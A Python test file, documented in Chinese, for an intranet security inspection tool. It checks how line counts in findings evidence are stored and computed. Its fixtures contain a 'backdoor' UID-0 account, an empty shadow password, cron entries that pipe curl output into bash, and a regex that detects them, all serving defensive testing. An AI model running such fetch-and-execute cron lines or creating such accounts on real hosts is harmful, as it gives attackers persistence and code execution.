"""`raw_lines_total` / `raw_lines_shown`：截断了多少行，要说得出数字。

## 为什么要两个数而不是一个布尔

"截断过"说不出"截了 32 行还是 1 行"，而这两者对"会不会漏掉关键行"完全不同。
所以契约层（v1.3）给的是两个计数，报告侧渲染成「显示 5/37 行」。

## 三条硬口径（都在下面钉住）

1. **`None` ≠ `0`**：`0` 是断言"一条都没命中"，`None` 是"这轮没统计"。
   报告侧不许拿 `len(raw_lines)` 冒充总数 —— 那个分母恒等于分子，写出来是 5/5，
   比不写更误导。
2. **不进指纹**：这两个数随命中行数变化。进指纹 = 同一问题每轮换一个指纹，
   去重与冷静期库全部失效（C 的 `alert_state.json` 第一个崩）。
3. **能落库再读回**：否则增量巡检读回历史 Finding 时数字会静默消失。

## 覆盖范围

引擎的 `evidence_from_events` 已自动填；本文件覆盖三个**自己拼 `raw_lines`** 的
checker（`account_audit` / `config_audit` / `cron_scan`）—— 它们原来拿不到这个数，
因为基线早于契约 v1.3。
"""

from __future__ import annotations

from datetime import datetime, timezone

import pytest

from intranet_inspection.checks._common import evidence_from_events
from intranet_inspection.checks.account_audit import PasswdAudit, PasswdAuditParams
from intranet_inspection.checks.config_audit import ConfigAudit, ConfigAuditParams
from intranet_inspection.checks.cron_scan import CronScan, CronScanParams
from intranet_inspection.context import Context, FileStat
from intranet_inspection.engine.state import finding_from_dict, finding_to_dict
from intranet_inspection.models import Evidence, Event, Finding, Severity

PASSWD = """\
root:x:0:0:root:/root:/bin/bash
backdoor:x:0:0::/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
dev:x:1001:1001::/home/dev:/bin/bash
"""

SHADOW = """\
root:$6$abc:19000:0:99999:7:::
backdoor::19000:0:99999:7:::
daemon:!:19000:0:99999:7:::
"""

SSHD = """\
# 注释行不计入分母
Port 22
PermitRootLogin yes
PasswordAuthentication yes
X11Forwarding yes
"""


def _reader(files):
    class _Reader:
        def __init__(self, mapping):
            self.files = dict(mapping)

        def exists(self, path):
            return path in self.files

        def stat(self, path):
            if path not in self.files:
                raise FileNotFoundError(path)
            return FileStat(path=path, size=len(self.files[path]), mtime=0.0, inode=1)

        def read_text(self, path, encoding=None):
            if path not in self.files:
                raise FileNotFoundError(path)
            return self.files[path]

        def read_bytes(self, path):
            return self.read_text(path).encode()

        def iter_lines(self, path):
            for lineno, line in enumerate(self.read_text(path).splitlines(), start=1):
                yield lineno, line

        def glob(self, pattern):
            return []

    return _Reader(files)


def _ctx(files):
    return Context(reader=_reader(files), dry_run=True)


# ------------------------------------------------------------------ 引擎侧


def test_evidence_from_events_counts_hits_and_kept_lines():
    events = [
        Event(
            ts=datetime(2026, 11, 13, tzinfo=timezone.utc),
            source="auth",
            raw=f"line {i}",
            fields={},
            locator=f"/var/log/auth.log:{i}",
        )
        for i in range(37)
    ]
    ev = evidence_from_events(events, reproduce="grep ssh /var/log/auth.log")

    assert ev.raw_lines_total == 37
    assert ev.raw_lines_shown == 5
    assert len(ev.raw_lines) == 5


def test_raw_line_counts_do_not_enter_fingerprint():
    """同一问题，命中行数从 3 变 37，指纹必须不变 —— 否则每轮都当新告警重报。"""
    def make(total, shown):
        return Finding(
            rule_id="ssh_brute_force",
            level=Severity.HIGH,
            title="暴力破解",
            subject="192.168.1.1",
            evidence=Evidence(
                raw_lines=["a"],
                locations=["/var/log/auth.log"],
                reproduce="grep ssh /var/log/auth.log",
                raw_lines_total=total,
                raw_lines_shown=shown,
            ),
        )

    assert make(37, 5).fingerprint == make(3, 1).fingerprint


@pytest.mark.parametrize("total,shown", [(37, 5), (None, None), (0, 0)])
def test_counts_survive_state_roundtrip(total, shown):
    """落库再读回，数字不能变；缺失不能补成 0。"""
    original = Finding(
        rule_id="cron_suspicious",
        level=Severity.HIGH,
        title="可疑定时任务",
        subject="/etc/cron.d/x",
        evidence=Evidence(
            raw_lines=["curl x | bash"],
            locations=["/etc/cron.d/x"],
            reproduce="cat /etc/cron.d/x",
            raw_lines_total=total,
            raw_lines_shown=shown,
        ),
    )
    back = finding_from_dict(original.to_dict())

    assert back.evidence.raw_lines_total == total
    assert back.evidence.raw_lines_shown == shown


def test_legacy_payload_without_counts_reads_as_none_not_zero():
    """v1.3 之前落库的 Finding 没有这两个键 —— 读回必须是 None（"未统计"），不能是 0。"""
    legacy = {
        "rule_id": "cron_suspicious",
        "level": "high",
        "title": "可疑定时任务",
        "subject": "/etc/cron.d/x",
        "evidence": {
            "raw_lines": ["curl x | bash"],
            "locations": ["/etc/cron.d/x"],
            "reproduce": "cat /etc/cron.d/x",
        },
    }
    back = finding_from_dict(legacy)

    assert back.evidence.raw_lines_total is None
    assert back.evidence.raw_lines_shown is None


# ------------------------------------------------------------------ 三个 checker


def test_passwd_audit_reports_uid_zero_and_empty_password_counts():
    findings = PasswdAudit(PasswdAuditParams()).run(_ctx({"/etc/passwd": PASSWD, "/etc/shadow": SHADOW}))
    by_subject = {(f.title.split("：")[0], f.subject): f for f in findings}

    uid0 = by_subject[("发现非授权 UID 0 账号", "backdoor")]
    # passwd 的非空行数（4 行）作分母
    assert (uid0.evidence.raw_lines_total, uid0.evidence.raw_lines_shown) == (4, 1)

    empty = by_subject[("账号无口令", "backdoor")]
    # shadow 是 3 行，passwd 是 4 行 —— 分母必须取该证据真正来自的那个文件
    assert (empty.evidence.raw_lines_total, empty.evidence.raw_lines_shown) == (3, 1)


def test_empty_password_evidence_carries_the_shadow_line():
    """证据里必须能看出查的是 shadow：两个文件前两段长得一样，只给名字+行号无法自证来源。"""
    findings = PasswdAudit(PasswdAuditParams()).run(_ctx({"/etc/passwd": PASSWD, "/etc/shadow": SHADOW}))
    empty = next(f for f in findings if f.title == "账号无口令：backdoor")

    assert empty.evidence.raw_lines == ["backdoor::19000:0:99999:7:::"]
    assert empty.evidence.locations == ["/etc/shadow:2"]


def test_config_audit_counts_directives_not_comments():
    """分母是**指令行**：注释与空行不算"从多少条配置里筛出来"。

    别小看这一条 —— 真实 sshd_config 有一两百行注释，按非空行算分母会变成 200 左右，
    「显示 1/200 行」看着像"只看了 1/200"的抽查，但其实 12 条指令全看过了。
    """
    findings = ConfigAudit(ConfigAuditParams(deny={"PermitRootLogin": ["yes"]})).run(
        _ctx({"/etc/ssh/sshd_config": SSHD})
    )
    hit = next(f for f in findings if "危险配置" in f.title)

    assert hit.evidence.raw_lines_total == 4  # 4 条指令；`# 注释行…` 不计
    assert hit.evidence.raw_lines_shown == 1


def test_cron_scan_counts_the_cron_file_lines():
    text = "SHELL=/bin/sh\n*/5 * * * * root curl -s http://e/x.sh | bash\n"
    checker = CronScan(CronScanParams(paths=["/etc/crontab"], patterns=[r"curl\s+.*\|\s*(ba)?sh"]))
    findings = checker.run(_ctx({"/etc/crontab": text}))

    assert len(findings) == 1
    assert (findings[0].evidence.raw_lines_total, findings[0].evidence.raw_lines_shown) == (2, 1)


def test_checkers_leave_counts_none_when_they_never_read_the_file():
    """没读到文件（不存在/不可读）时不出结论 —— 这是"没查"，不是"查了没命中"。

    顺带钉住一个容易写错的地方：`_note()` 出的"子检查未执行"是 INFO 说明，
    它也不该带伪造的计数。
    """
    findings = PasswdAudit(PasswdAuditParams()).run(_ctx({"/etc/passwd": PASSWD}))
    note = next(f for f in findings if f.title == "子检查未执行")

    assert note.evidence.raw_lines_total is None
